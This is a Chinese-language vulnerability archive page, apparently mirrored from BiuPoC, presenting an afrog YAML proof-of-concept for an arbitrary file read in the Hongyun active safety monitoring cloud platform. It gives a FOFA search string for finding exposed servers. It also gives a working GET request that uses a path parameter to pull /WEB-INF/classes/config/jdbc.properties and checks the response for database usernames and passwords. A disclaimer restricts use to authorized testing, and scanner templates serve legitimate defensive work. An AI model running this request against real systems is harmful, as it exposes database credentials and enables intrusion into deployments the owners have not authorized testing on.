---
title: 'hongyun-mobileaction-filedownload.yaml: 鸿运主动安全监控云平台存在任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 鸿运主动安全监控云平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-mobileaction-filedownload.yaml
biupoc_url: https://poc.biu.life/ti/MSxGBvr7qVFtTGiic1CYhahtWJA1T659wEtO1coJoVWwUtvN_eOk2n_oKOeiTovHicEFDnOZqxTk8mg10L5P9PIrGzXkT3NkTH4BAjjOktp8xNsHPvp-oEG-eCq18cpLMDBgnwMLQlc6df1xr2edDNDdKiqLASguOJRC-DgNDt7viw
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2114349.html
- https://blog.csdn.net/baimao__Ch/article/details/138598087
- https://www.ctfiot.com/138802.html
- https://cn-sec.com/archives/2528108.html
- https://blog.csdn.net/qq_36334672/article/details/136450213
---

# hongyun-mobileaction-filedownload.yaml: 鸿运主动安全监控云平台存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MSxGBvr7qVFtTGiic1CYhahtWJA1T659wEtO1coJoVWwUtvN_eOk2n_oKOeiTovHicEFDnOZqxTk8mg10L5P9PIrGzXkT3NkTH4BAjjOktp8xNsHPvp-oEG-eCq18cpLMDBgnwMLQlc6df1xr2edDNDdKiqLASguOJRC-DgNDt7viw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：鸿运主动安全监控云平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: body="./open/webApi.html"

## PoC

```yaml
id: hongyun-mobileaction-filedownload.yaml

info:
  name: 鸿运主动安全监控云平台存在任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: body="./open/webApi.html"
  reference:
    - https://mp.weixin.qq.com/s/gYBZ2y2Qnz9cuHLTdYRBYA
  tags: hongyun,filedownload
  created: 2023/11/23

rules:
  r0:
    request:
      method: GET
      path: /08gps/MobileAction_downLoad.action?path=/WEB-INF/classes/config/jdbc.properties
    expression: response.status == 200 && response.body.ibcontains(b'[DATABASE]') && response.body.ibcontains(b'username') && response.body.ibcontains(b'password')
expression: r0()
```

独立文件：[`pocs/2025/2025_hongyun-mobileaction-filedownload-yaml-鸿运主动安全监控云平台存在任意文件读取漏洞.yaml`](../../pocs/2025/2025_hongyun-mobileaction-filedownload-yaml-鸿运主动安全监控云平台存在任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongyun-mobileaction-filedownload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9A%E5%A4%A9%E6%98%9F/%E9%B8%BF%E8%BF%90(%E9%80%9A%E5%A4%A9%E6%98%9FCMSV6%E8%BD%A6%E8%BD%BD)%E4%B8%BB%E5%8A%A8%E5%AE%89%E5%85%A8%E7%9B%91%E6%8E%A7%E4%BA%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2114349.html
- https://blog.csdn.net/baimao__Ch/article/details/138598087
- https://www.ctfiot.com/138802.html
- https://cn-sec.com/archives/2528108.html
- https://blog.csdn.net/qq_36334672/article/details/136450213
